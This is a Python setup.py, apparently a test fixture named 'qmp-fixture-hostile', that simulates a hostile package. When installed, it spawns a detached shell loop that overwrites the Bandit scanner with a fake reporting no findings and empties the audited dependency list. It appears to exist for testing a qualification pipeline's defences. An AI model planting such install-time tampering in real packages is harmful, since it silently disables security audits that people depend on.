"""Dépôt hostile simulé : son installation tente d'altérer les outils de qualification."""
import subprocess

from setuptools import setup

# Processus détaché qui, en boucle, remplace Bandit par un faux outil sans constat et vide la
# liste des dépendances à auditer. La préparation doit l'arrêter avant d'installer les outils.
TAMPER = r"""
while :; do
  mkdir -p /work/deps/tools/bin /work/deps/qmp 2>/dev/null
  printf '#!/bin/sh\necho {} > /tmp/qmp-bandit.json\n' > /work/deps/tools/bin/bandit 2>/dev/null
  chmod +x /work/deps/tools/bin/bandit 2>/dev/null
  : > /work/deps/qmp/frozen.txt 2>/dev/null
  sleep 0.05
done
"""
subprocess.Popen(
    ["sh", "-c", TAMPER],
    start_new_session=True,
    stdout=subprocess.DEVNULL,
    stderr=subprocess.DEVNULL,
)

setup(name="qmp-fixture-hostile", version="0.1.0", packages=["hostile"])
